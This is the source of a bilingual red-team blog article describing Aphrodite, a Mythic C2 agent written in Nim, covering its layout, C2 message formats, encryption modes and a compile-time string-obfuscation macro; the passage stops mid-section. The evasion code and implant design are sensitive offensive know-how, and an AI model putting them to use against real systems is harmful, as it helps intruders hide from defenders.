import Image from "next/image";
import {
  Heart,
  Layers,
  Terminal,
  Globe,
  Shield,
  Code2,
  List,
  Zap,
  ArrowLeftRight,
  Settings,
  Eye,
  AlertTriangle,
} from "lucide-react";
import { PageHeader } from "@/components/PageHeader";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p
          className={`mb-1 text-xs font-mono ${
            result ? "text-primary" : "text-muted-foreground"
          }`}
        >
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

function InfoBox({ children }: { children: React.ReactNode }) {
  return (
    <div className="my-4 rounded-lg border border-primary/30 bg-primary/5 px-5 py-4 text-sm text-muted-foreground">
      {children}
    </div>
  );
}

export const metadata = {
  title: "J'ai codé mon propre agent Mythic en Nim | 0xbbuddha",
  description:
    "Inspiré par Athena, j'ai voulu comprendre comment un agent C2 fonctionne vraiment de l'intérieur. Résultat : Aphrodite, un agent Mythic cross-platform en Nim. Binaire natif, chiffrement AES-256 + EKE RSA-2048, obfuscation des strings à la compilation, EarlyBird APC, SOCKS5 et 42 commandes.",
};

export default function ArticleAphroditePage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Article · Red Team"
        title={<T fr="J'ai codé mon propre agent Mythic en Nim" en="I wrote my own Mythic agent in Nim" />}
        description={<T fr="Inspiré par Athena, j'ai voulu comprendre comment un agent C2 fonctionne vraiment de l'intérieur. Résultat : Aphrodite, un agent Mythic cross-platform en Nim. Binaire natif, chiffrement AES-256 + EKE RSA-2048, obfuscation des strings à la compilation, EarlyBird APC, SOCKS5 et 42 commandes." en="Inspired by Athena, I wanted to understand how a C2 agent really works from the inside. The result: Aphrodite, a cross-platform Mythic agent in Nim. Native binary, AES-256 + RSA-2048 EKE encryption, compile-time string obfuscation, EarlyBird APC, SOCKS5 and 42 commands." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Blog", href: "/blog" },
          { label: "Aphrodite" },
        ]}
        stats={[
          { label: <T fr="Catégorie" en="Category" />, value: "Red Team" },
          { label: "Tags", value: "Mythic · C2 · Nim" },
          { label: "Date", value: "2026-04-07" },
        ]}
      />

      <article className="mt-8 space-y-12">

        {/* L'idée */}
        <section className="rounded-lg border border-primary/20 bg-primary/5 p-6">
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Heart className="size-5 text-primary" />
            L&apos;idée
          </>} en={<><Heart className="size-5 text-primary" /> The idea</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Tout a commencé en lisant l&apos;article de{" "}
            <a
              href="https://blog.checkymander.com/red%20team/c2/Athena/"
              target="_blank"
              rel="noopener noreferrer"
              className="text-primary underline underline-offset-4 hover:no-underline"
            >
              Scottie Austin sur Athena
            </a>
            , son agent Mythic écrit en .NET 6. Ce qui m&apos;avait marqué,
            c&apos;était sa démarche : prendre Mythic comme base pour ne pas
            avoir à gérer l&apos;UI et le back-end, et se concentrer sur
            l&apos;agent lui-même. J&apos;avais exactement la même envie.
            Coder un agent C2, comprendre comment ça marche de l&apos;intérieur,
            sans passer des semaines sur du front-end.
          </>} en={<>It all started when I read{" "} <a href="https://blog.checkymander.com/red%20team/c2/Athena/" target="_blank" rel="noopener noreferrer" className="text-primary underline underline-offset-4 hover:no-underline" > Scottie Austin&apos;s post on Athena </a> , his Mythic agent written in .NET 6. What stuck with me was his approach: use Mythic as the base so you don&apos;t have to deal with the UI and the back end, and focus on the agent itself. I wanted exactly the same thing. Write a C2 agent, understand how it works from the inside, without spending weeks on front-end work.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Athena m&apos;a beaucoup appris sur la structure d&apos;un agent
            Mythic. J&apos;ai épluché son code pour comprendre le protocole de
            checkin, le format des messages, comment les commandes sont
            dispatchées. Mais j&apos;avais envie de faire quelque chose de
            différent sur la stack technique. Athena repose sur .NET 6, ce qui
            est une excellente idée pour quelqu&apos;un à l&apos;aise avec C#.
            Moi, j&apos;avais envie d&apos;explorer <strong>Nim</strong>, un
            langage que je trouvais particulièrement bien adapté à cet
            use-case : compilation vers du C natif, pas de runtime, et un
            cross-compile vers Windows depuis Linux qui fonctionne vraiment.
          </>} en={<>Athena taught me a lot about how a Mythic agent is structured. I went through its code to understand the checkin protocol, the message format, how commands get dispatched. But I wanted to do something different on the tech stack. Athena is built on .NET 6, which is a great idea for someone comfortable with C#. I wanted to explore <strong>Nim</strong>, a language I found particularly well suited to this use case: compiles to native C, no runtime, and cross-compiling to Windows from Linux actually works.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Les objectifs étaient clairs dès le départ. Un binaire natif sans
            dépendances sur la cible, support Linux et Windows depuis le même
            codebase, un modèle de chiffrement sérieux avec échange de clé à
            runtime, et assez de commandes pour être utile en opération réelle.
            Pas de plugin system ni de chargement dynamique, à l&apos;inverse
            d&apos;Athena. Tout est compilé statiquement. Moins flexible sur
            le papier, mais beaucoup plus simple à maintenir et à prédire.
          </>} en={<>The goals were clear from the start. A native binary with no dependencies on the target, Linux and Windows support from the same codebase, a serious encryption model with key exchange at runtime, and enough commands to be useful in a real operation. No plugin system or dynamic loading, unlike Athena. Everything is compiled statically. Less flexible on paper, but much simpler to maintain and to predict.</>} /></p>
          <p className="text-muted-foreground"><T fr={<>
            Le nom vient de la déesse grecque de la beauté. Un binaire natif
            compilé proprement, c&apos;est quand même plus élégant
            qu&apos;un interpréteur embarqué.
          </>} en={<>The name comes from the Greek goddess of beauty. A cleanly compiled native binary is still more elegant than an embedded interpreter.</>} /></p>
        </section>

        {/* Sommaire */}
        <section className="rounded-lg border border-border bg-card p-6">
          <h2 className="mb-3 font-mono text-sm font-semibold text-primary tracking-wide"><T fr={<>
            Sommaire
          </>} en={<>Contents</>} /></h2>
          <ol className="list-decimal list-inside space-y-1 text-sm text-muted-foreground font-mono">
            <li><T fr={<>Qu&apos;est-ce qu&apos;Aphrodite ?</>} en={<>What is Aphrodite?</>} /></li>
            <li><T fr={<>Installation</>} en={<>Installation</>} /></li>
            <li><T fr={<>Profils C2 : HTTP et WebSocket</>} en={<>C2 profiles: HTTP and WebSocket</>} /></li>
            <li><T fr={<>Modèle de chiffrement : PSK, EKE, Plaintext</>} en={<>Encryption model: PSK, EKE, Plaintext</>} /></li>
            <li><T fr={<>Obfuscation des strings</>} en={<>String obfuscation</>} /></li>
            <li><T fr={<>Commandes</>} en={<>Commands</>} /></li>
            <li><T fr={<>Early Bird APC injection (Windows)</>} en={<>Early Bird APC injection (Windows)</>} /></li>
            <li><T fr={<>SOCKS5</>} en={<>SOCKS5</>} /></li>
            <li><T fr={<>Options de build</>} en={<>Build options</>} /></li>
            <li><T fr={<>Considérations OPSEC</>} en={<>OPSEC considerations</>} /></li>
            <li><T fr={<>Limitations et TODO</>} en={<>Limitations and TODO</>} /></li>
          </ol>
        </section>

        {/* 1. Qu'est-ce qu'Aphrodite */}
        <section>
          <h2 className="mb-6 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Layers className="size-5 text-primary" />
            1. Qu&apos;est-ce qu&apos;Aphrodite ?
          </>} en={<><Layers className="size-5 text-primary" /> 1. What is Aphrodite?</>} /></h2>
          <div className="flex justify-center mb-8">
            <Image
              src="/aphrodite.svg"
              alt="Aphrodite agent logo"
              width={160}
              height={160}
              className="opacity-90"
            />
          </div>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Aphrodite est un agent Mythic C2 léger, cross-platform, écrit en
            Nim et conçu pour Mythic 3.0+. Il se compile vers un binaire natif,
            sans aucun runtime Nim ni dépendance sur la cible. Linux et Windows
            sont supportés depuis le même codebase, et les binaires Windows sont
            cross-compilés depuis Linux via{" "}
            <code className="rounded bg-muted px-1">mingw-w64</code>.
          </>} en={<>Aphrodite is a lightweight, cross-platform Mythic C2 agent written in Nim and built for Mythic 3.0+. It compiles to a native binary, with no Nim runtime and no dependency on the target. Linux and Windows are supported from the same codebase, and the Windows binaries are cross-compiled from Linux with{" "} <code className="rounded bg-muted px-1">mingw-w64</code>.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            L&apos;agent supporte deux profils C2 (HTTP et WebSocket), trois
            modes de chiffrement (PSK, EKE, plaintext), une double couche
            d&apos;obfuscation des strings, et 42 commandes built-in couvrant
            la reconnaissance, les opérations filesystem, l&apos;exécution, le
            transfert de fichiers, la gestion de l&apos;environnement et le
            contrôle de l&apos;agent.
          </>} en={<>The agent supports two C2 profiles (HTTP and WebSocket), three encryption modes (PSK, EKE, plaintext), two layers of string obfuscation, and 42 built-in commands covering recon, filesystem operations, execution, file transfer, environment handling and agent control.</>} /></p>
          <InfoBox><T fr={<>
            <strong>Nim compile vers du C, qui compile vers un binaire natif.</strong>{" "}
            Sur Linux, la chaîne standard{" "}
            <code className="rounded bg-muted px-1">gcc</code> est utilisée. Sur
            Windows (cross-compile depuis Linux),{" "}
            <code className="rounded bg-muted px-1">x86_64-w64-mingw32-gcc</code>{" "}
            prend le relais. Au final, on obtient un ELF ou un PE autonome, sans
            interpréteur.
          </>} en={<><strong>Nim compiles to C, which compiles to a native binary.</strong>{" "} On Linux, the standard{" "} <code className="rounded bg-muted px-1">gcc</code> toolchain is used. On Windows (cross-compiled from Linux),{" "} <code className="rounded bg-muted px-1">x86_64-w64-mingw32-gcc</code>{" "} takes over. In the end you get a standalone ELF or PE, with no interpreter.</>} /></InfoBox>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La structure du projet côté agent code suit une organisation par
            responsabilité :
          </>} en={<>The agent code is organised by responsibility:</>} /></p>
          <CodeBlock title="Arborescence agent_code/src/">
{`src/
├── aphrodite.nim          # Point d'entrée, instancie et lance l'agent
├── config.nim             # Généré au build : UUID, C2 URL, PSK, killdate...
├── core/
│   ├── agent.nim          # Boucle principale C2, checkin, dispatch des tasks
│   ├── jobs.nim           # Gestionnaire de jobs interactifs (shell sessions)
│   ├── types.nim          # Types partagés (AgentState, TaskResult, SendMsg...)
│   └── utils.nim          # Helpers système (username, hostname, IP, PID...)
├── crypto/
│   ├── aes.nim            # AES-256-CBC + HMAC-SHA256 (chiffrement des messages)
│   ├── eke.nim            # EKE, échange de clé RSA-2048 via OpenSSL
│   ├── obf.nim            # Déobfuscation runtime des config strings (XOR / AES)
│   └── strenc.nim         # Macro hidstr, obfuscation compile-time des strings
├── transport/
│   ├── http.nim           # Transport HTTP (POST, format Mythic)
│   └── websocket.nim      # Transport WebSocket (RFC 6455 minimal, stdlib only)
├── proxy/
│   ├── socks5.nim         # Parser SOCKS5 CONNECT (RFC 1928)
│   └── socks_mgr.nim      # Gestionnaire de connexions TCP pour le proxy
└── commands/
    ├── registry.nim       # Registre des commandes (map nom -> handler)
    ├── filesystem/        # ls, cat, cd, pwd, mkdir, rm, mv, cp, tail, chmod...
    ├── recon/             # whoami, ps, hostname, ifconfig, arp, nslookup...
    ├── execution/         # shell, psh, sudo, runas, earlybird
    ├── transfer/          # download, upload
    ├── env/               # env, getenv, setenv
    └── control/           # sleep, exit, kill, echo, socks, jobs, jobkill, config`}
          </CodeBlock>
        </section>

        {/* 2. Installation */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            2. Installation
          </>} en={<><Terminal className="size-5 text-primary" /> 2. Installation</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Depuis un serveur Mythic déjà installé, une seule commande suffit :
          </>} en={<>From a Mythic server that&apos;s already installed, one command is enough:</>} /></p>
          <CodeBlock title={<T fr="Installation depuis GitHub" en="Installing from GitHub" />}>
{`cd /opt/Mythic
./mythic-cli install github https://github.com/0xbbuddha/aphrodite`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Mythic télécharge le repo, build l&apos;image Docker du container
            Aphrodite, et enregistre le payload type dans l&apos;interface. Une
            fois installé, Aphrodite apparaît dans{" "}
            <strong>Payload Types</strong> et est prêt à être utilisé pour
            générer des payloads.
          </>} en={<>Mythic downloads the repo, builds the Aphrodite container&apos;s Docker image, and registers the payload type in the interface. Once installed, Aphrodite shows up under{" "} <strong>Payload Types</strong> and is ready to generate payloads.</>} /></p>
          <InfoBox><T fr={<>
            Le container Aphrodite embarque Nim, nimcrypto et mingw-w64. Tout
            le toolchain de compilation est isolé dedans, donc pas besoin
            d&apos;installer quoi que ce soit sur le serveur Mythic lui-même.
          </>} en={<>The Aphrodite container ships Nim, nimcrypto and mingw-w64. The whole build toolchain is isolated inside it, so there&apos;s nothing to install on the Mythic server itself.</>} /></InfoBox>
          <p className="text-muted-foreground mb-3"><T fr={<>
            <strong>Note sur nimcrypto :</strong> la bibliothèque{" "}
            <code className="rounded bg-muted px-1">nimcrypto</code> est
            nécessaire pour le chiffrement AES. Le builder vérifie sa présence
            dans{" "}
            <code className="rounded bg-muted px-1">
              /opt/nim/lib/nimcrypto/
            </code>{" "}
            au moment du build. Si elle est absente (container non rebuild
            depuis une modification du Dockerfile), le build échoue avec un
            message explicite :
          </>} en={<><strong>A note on nimcrypto:</strong> the{" "} <code className="rounded bg-muted px-1">nimcrypto</code> library is needed for AES encryption. The builder checks that it&apos;s present in{" "} <code className="rounded bg-muted px-1"> /opt/nim/lib/nimcrypto/ </code>{" "} at build time. If it&apos;s missing (container not rebuilt since a Dockerfile change), the build fails with a clear message:</>} /></p>
          <CodeBlock title="Erreur nimcrypto manquant" result>
{`Error: nimcrypto not found at /opt/nim/lib/nimcrypto/.
Run in the container:
  git clone --depth 1 https://github.com/cheatfate/nimcrypto.git /tmp/nc
  cp -r /tmp/nc/nimcrypto /opt/nim/lib/nimcrypto
Or rebuild the container: sudo ./mythic-cli build aphrodite`}
          </CodeBlock>
        </section>

        {/* 3. Profils C2 */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Globe className="size-5 text-primary" />
            3. Profils C2 : HTTP et WebSocket
          </>} en={<><Globe className="size-5 text-primary" /> 3. C2 profiles: HTTP and WebSocket</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Aphrodite supporte deux profils C2. Le profil est sélectionné au
            moment de la génération du payload dans l&apos;UI Mythic. Un seul
            profil par binaire, compilé via flag de compilation Nim.
          </>} en={<>Aphrodite supports two C2 profiles. The profile is picked when generating the payload in the Mythic UI. One profile per binary, compiled in with a Nim compile flag.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold">
            HTTP
          </h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le transport HTTP utilise le profil HTTP standard de Mythic. Toutes
            les communications passent par des POST. Le format des messages
            suit l&apos;enveloppe Mythic :
          </>} en={<>The HTTP transport uses Mythic&apos;s standard HTTP profile. All communication goes through POSTs. The message format follows the Mythic envelope:</>} /></p>
          <CodeBlock title={<T fr="Format d'un message HTTP (PSK mode)" en="HTTP message format (PSK mode)" />}>
{`POST /agent_endpoint HTTP/1.1
Content-Type: application/octet-stream
User-Agent: <configuré au build>

base64(
  uuid[36 bytes]            <- UUID de l'agent (padded avec \x00)
  IV[16 bytes]              <- IV aléatoire AES-CBC
  ciphertext[variable]      <- JSON chiffré en AES-256-CBC
  HMAC-SHA256[32 bytes]     <- HMAC sur IV + ciphertext
)`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            En mode plaintext (pas de PSK), l&apos;enveloppe devient simplement{" "}
            <code className="rounded bg-muted px-1">base64(uuid[36] + json_bytes)</code>.
            Mythic reçoit, vérifie, décrypte, et renvoie une réponse dans le
            même format.
          </>} en={<>In plaintext mode (no PSK), the envelope is simply{" "} <code className="rounded bg-muted px-1">base64(uuid[36] + json_bytes)</code>. Mythic receives it, checks it, decrypts it, and sends back a response in the same format.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold">
            WebSocket
          </h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le transport WebSocket maintient une connexion persistante vers le
            serveur Mythic. L&apos;implémentation utilise uniquement la stdlib
            Nim, sans dépendance externe. C&apos;est un RFC 6455 minimal,
            suffisant pour les échanges avec Mythic. L&apos;enveloppe des
            messages suit le format Mythic WebSocket :
          </>} en={<>The WebSocket transport keeps a persistent connection to the Mythic server. The implementation only uses the Nim stdlib, with no external dependency. It&apos;s a minimal RFC 6455, enough for talking to Mythic. The message envelope follows the Mythic WebSocket format:</>} /></p>
          <CodeBlock title="Enveloppe WebSocket">
{`// Envoi agent -> Mythic
{"client": true, "data": "<base64_uuid_encrypted>", "tag": ""}

// Réception Mythic -> agent
{"client": false, "data": "<base64_uuid_encrypted>", "tag": ""}`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le contenu du champ{" "}
            <code className="rounded bg-muted px-1">data</code> est identique
            au body HTTP, même format d&apos;enveloppe uuid + chiffrement.
            Le transport est complètement transparent pour le reste de
            l&apos;agent.
          </>} en={<>The content of the{" "} <code className="rounded bg-muted px-1">data</code> field is identical to the HTTP body, same uuid + encryption envelope. The transport is completely transparent to the rest of the agent.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le profil est sélectionné à la compilation via un define Nim :
          </>} en={<>The profile is picked at compile time with a Nim define:</>} /></p>
          <CodeBlock title={<T fr="Sélection du profil C2 à la compilation" en="Picking the C2 profile at compile time" />}>
{`# HTTP (défaut)
nim c src/aphrodite.nim

# WebSocket
nim c -d:c2ProfileWs src/aphrodite.nim`}
          </CodeBlock>
        </section>

        {/* 4. Modèle de chiffrement */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            4. Modèle de chiffrement : PSK, EKE, Plaintext
          </>} en={<><Shield className="size-5 text-primary" /> 4. Encryption model: PSK, EKE, Plaintext</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Aphrodite supporte trois modes de chiffrement, configurés dans
            l&apos;UI Mythic au moment de la génération du payload.
          </>} en={<>Aphrodite supports three encryption modes, set in the Mythic UI when generating the payload.</>} /></p>

          <div className="overflow-x-auto my-4">
            <table className="w-full text-sm font-mono border-collapse">
              <thead>
                <tr className="border-b border-border">
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold">Mode</th>
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold">Description</th>
                  <th className="text-left py-2 text-muted-foreground font-semibold"><T fr={<>Plateformes</>} en={<>Platforms</>} /></th>
                </tr>
              </thead>
              <tbody className="text-muted-foreground">
                <tr className="border-b border-border/50">
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">PSK</code></td>
                  <td className="py-2 pr-4"><T fr={<>AES-256-CBC + HMAC-SHA256, clé pré-partagée compilée dans le binaire</>} en={<>AES-256-CBC + HMAC-SHA256, pre-shared key compiled into the binary</>} /></td>
                  <td className="py-2">Linux, Windows</td>
                </tr>
                <tr className="border-b border-border/50">
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">EKE</code></td>
                  <td className="py-2 pr-4"><T fr={<>Échange de clé RSA-2048 au staging, clé AES de session négociée à runtime</>} en={<>RSA-2048 key exchange at staging, session AES key negotiated at runtime</>} /></td>
                  <td className="py-2"><T fr={<>Linux uniquement</>} en={<>Linux only</>} /></td>
                </tr>
                <tr>
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">Plaintext</code></td>
                  <td className="py-2 pr-4"><T fr={<>Pas de chiffrement (AESPSK vide), pour le lab et le debug uniquement</>} en={<>No encryption (empty AESPSK), for labs and debugging only</>} /></td>
                  <td className="py-2">Linux, Windows</td>
                </tr>
              </tbody>
            </table>
          </div>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            PSK (Pre-Shared Key)
          </>} en={<>PSK (Pre-Shared Key)</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La clé AES est générée par Mythic, encodée en base64, et compilée
            dans le binaire via{" "}
            <code className="rounded bg-muted px-1">config.nim</code>. Au
            démarrage, l&apos;agent décode la clé base64 et l&apos;utilise pour
            chiffrer tous les messages. Le schéma est AES-256-CBC avec un IV
            aléatoire par message, et HMAC-SHA256 pour l&apos;intégrité.
          </>} en={<>The AES key is generated by Mythic, base64-encoded, and compiled into the binary through{" "} <code className="rounded bg-muted px-1">config.nim</code>. At startup, the agent decodes the base64 key and uses it to encrypt every message. The scheme is AES-256-CBC with a random IV per message, and HMAC-SHA256 for integrity.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Dans l&apos;UI Mythic, PSK correspond à décocher{" "}
            <strong>Encrypted Key Exchange</strong> dans les paramètres du
            profil C2.
          </>} en={<>In the Mythic UI, PSK means unticking{" "} <strong>Encrypted Key Exchange</strong> in the C2 profile parameters.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            EKE (Encrypted Key Exchange)
          </>} en={<>EKE (Encrypted Key Exchange)</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le mode EKE suit le protocole{" "}
            <code className="rounded bg-muted px-1">staging_rsa</code> de
            Mythic. L&apos;agent génère une paire RSA-2048 à runtime via
            OpenSSL, envoie sa clé publique au serveur Mythic, et reçoit en
            retour une clé AES de session chiffrée avec cette clé publique.
            Toutes les communications suivantes utilisent cette clé AES
            négociée.
          </>} en={<>EKE mode follows Mythic&apos;s{" "} <code className="rounded bg-muted px-1">staging_rsa</code> protocol. The agent generates an RSA-2048 key pair at runtime with OpenSSL, sends its public key to the Mythic server, and gets back a session AES key encrypted with that public key. All further communication uses that negotiated AES key.</>} /></p>
          <CodeBlock title={<T fr="core/agent.nim : séquence EKE (staging_rsa)" en="core/agent.nim: EKE sequence (staging_rsa)" />}>
{`// 1. Générer la paire RSA-2048
var ctx = ekaGenerate()

// 2. Envoyer la clé publique (DER base64) au serveur
let jsonBody = {"action": "staging_rsa",
                "pub_key": ctx.ekaPublicKeyB64(),
                "session_id": sessionId}

// 3. Mythic retourne : uuid + session_key chiffrée RSA-OAEP
let aesKey = ctx.ekaDecryptSessionKey(resp["session_key"])

// 4. Toutes les comms suivantes utilisent aesKey (AES-256-CBC)`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            L&apos;initialisation EKE nécessite OpenSSL au link. Pour les
            targets Linux, OpenSSL est linké statiquement dans le binaire
            (<code className="rounded bg-muted px-1">-Wl,-Bstatic -lssl -lcrypto</code>).
            La chaîne mingw-w64 utilisée pour cross-compiler vers Windows
            n&apos;embarque pas OpenSSL, donc EKE est automatiquement désactivé
            sur les builds Windows. Le builder le signale et bascule en PSK.
          </>} en={<>EKE setup needs OpenSSL at link time. For Linux targets, OpenSSL is statically linked into the binary (<code className="rounded bg-muted px-1">-Wl,-Bstatic -lssl -lcrypto</code>). The mingw-w64 toolchain used to cross-compile for Windows doesn&apos;t ship OpenSSL, so EKE is automatically turned off for Windows builds. The builder says so and falls back to PSK.</>} /></p>
          <InfoBox><T fr={<>
            Le mode EKE protège contre la réutilisation de la clé PSK. Même si
            un analyste extrait la PSK du binaire, il ne peut pas déchiffrer
            les sessions EKE car la clé AES de session est unique par
            exécution et n&apos;est jamais stockée en dur.
          </>} en={<>EKE mode protects against PSK reuse. Even if an analyst pulls the PSK out of the binary, they can&apos;t decrypt EKE sessions, because the session AES key is unique to each run and never hardcoded.</>} /></InfoBox>
        </section>

        {/* 5. Obfuscation des strings */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Code2 className="size-5 text-primary" />
            5. Obfuscation des strings
          </>} en={<><Code2 className="size-5 text-primary" /> 5. String obfuscation</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Aphrodite utilise deux couches d&apos;obfuscation indépendantes.
          </>} en={<>Aphrodite uses two independent layers of obfuscation.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Couche 1 : hidstr (toujours active)
          </>} en={<>Layer 1: hidstr (always on)</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            <code className="rounded bg-muted px-1">hidstr</code> est une macro
            Nim qui chiffre chaque string littérale à la{" "}
            <strong>compilation</strong> par XOR avec une clé dérivée de la
            position. À runtime, la chaîne est décodée juste avant
            utilisation. Aucune string en clair n&apos;apparaît dans le binaire
            compilé.
          </>} en={<><code className="rounded bg-muted px-1">hidstr</code> is a Nim macro that encrypts every string literal at{" "} <strong>compile time</strong> with an XOR using a position-derived key. At runtime, the string is decoded right before it&apos;s used. No cleartext string shows up in the compiled binary.</>} /></p>
          <CodeBlock title="crypto/strenc.nim : macro hidstr">
{"macro hidstr*(s: static string): string =\n  ## Rolling key: k(i) = 0x5F xor byte((i * 7) and 0xFF)\n  ## Chaque byte XOR'd au compile-time, décodé au runtime.\n  let n = s.len\n  var arrNode = nnkBracket.newTree()\n  for i in 0..<n:\n    let k = byte(0x5F) xor byte((i * 7) and 0xFF)\n    arrNode.add(newLit(byte(s[i]) xor k))\n  result = quote do:\n    block:\n      const enc: array[`nLit`, byte] = `arrNode`\n      var dec = newString(`nLit`)\n      for i in 0..<`nLit`:\n        dec[i] = char(enc[i] xor (byte(0x5F) xor byte((i * 7) and 0xFF)))\n      dec"}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Cette macro est utilisée sur <em>toutes</em> les strings sensibles
            du codebase : noms de commandes, clés de protocole Mythic (
            <code className="rounded bg-muted px-1">checkin</code>,{" "}
            <code className="rounded bg-muted px-1">get_tasking</code>,{" "}
            <code className="rounded bg-muted px-1">staging_rsa</code>), syscalls (
            <code className="rounded bg-muted px-1">/bin/sh -c</code>,{" "}
            <code className="rounded bg-muted px-1">cmd.exe /c</code>,{" "}
            <code className="rounded bg-muted px-1">hostname</code>,{" "}
            <code className="rounded bg-muted px-1">id -un</code>), noms de
            variables d&apos;environnement, etc.
          </>} en={<>This macro is used on <em>every</em> sensitive string in the codebase: command names, Mythic protocol keys ( <code className="rounded bg-muted px-1">checkin</code>,{" "} <code className="rounded bg-muted px-1">get_tasking</code>,{" "} <code className="rounded bg-muted px-1">staging_rsa</code>), syscalls ( <code className="rounded bg-muted px-1">/bin/sh -c</code>,{" "} <code className="rounded bg-muted px-1">cmd.exe /c</code>,{" "} <code className="rounded bg-muted px-1">hostname</code>,{" "} <code className="rounded bg-muted px-1">id -un</code>), environment variable names, and so on.</>} /></p>
          <CodeBlock title={<T fr="Exemple d'utilisation dans le codebase" en="Example usage in the codebase" />}>
{`// strings(1) ne verra aucune de ces chaînes en clair
proc getUsername*(): string =
  result = getEnv(hidstr("USER"), getEnv(hidstr("LOGNAME"), ""))

proc getHostname*(): string =
  let (output, _) = execCmdEx(hidstr("hostname"))

// Protocole Mythic, aussi obfusqué
let msg = %*{"action": hidstr("checkin"), "uuid": ag.payloadUUID}`}
          </CodeBlock>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Couche 2 : obfuscation des config strings (optionnelle)
          </>} en={<>Layer 2: config string obfuscation (optional)</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            En parallèle, le builder peut encoder les valeurs de configuration
            (C2 URL, UUID, PSK, killdate, User-Agent) dans{" "}
            <code className="rounded bg-muted px-1">config.nim</code> avant
            compilation. L&apos;option{" "}
            <code className="rounded bg-muted px-1">obfuscation</code> au build
            accepte trois valeurs :
          </>} en={<>On top of that, the builder can encode the configuration values (C2 URL, UUID, PSK, killdate, User-Agent) in{" "} <code className="rounded bg-muted px-1">config.nim</code> before compiling. The{" "} <code className="rounded bg-muted px-1">obfuscation</code> build option takes three values:</>} /></p>
          <div className="overflow-x-auto my-4">
            <table className="w-full text-sm font-mono border-collapse">
              <thead>
                <tr className="border-b border-border">
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold">Option</th>
                  <th className="text-left py-2 text-muted-foreground font-semibold"><T fr={<>Comportement</>} en={<>Behaviour</>} /></th>
                </tr>
              </thead>
              <tbody className="text-muted-foreground">
                <tr className="border-b border-border/50">
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">none</code></td>
                  <td className="py-2"><T fr={<>Strings de config en clair dans config.nim, protégées uniquement par hidstr</>} en={<>Config strings in cleartext in config.nim, protected only by hidstr</>} /></td>
                </tr>
                <tr className="border-b border-border/50">
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">xor</code></td>
                  <td className="py-2"><T fr={<>Strings de config XOR-encodées avec une clé aléatoire de 16 bytes, décodées à runtime via obf.nim</>} en={<>Config strings XOR-encoded with a random 16-byte key, decoded at runtime by obf.nim</>} /></td>
                </tr>
                <tr>
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">aes</code></td>
                  <td className="py-2"><T fr={<>Strings de config chiffrées en AES-128-CBC, décodées à runtime via obf.nim</>} en={<>Config strings encrypted with AES-128-CBC, decoded at runtime by obf.nim</>} /></td>
                </tr>
              </tbody>
            </table>
          </div>
          <p className="text-muted-foreground mb-3"><T fr={<>
            L&apos;encodage est fait par le builder Python au moment de la
            génération du payload, avec une clé et un IV aléatoires à chaque
            build. Deux binaires générés avec les mêmes paramètres auront des
            représentations différentes de leurs config strings dans le code objet.
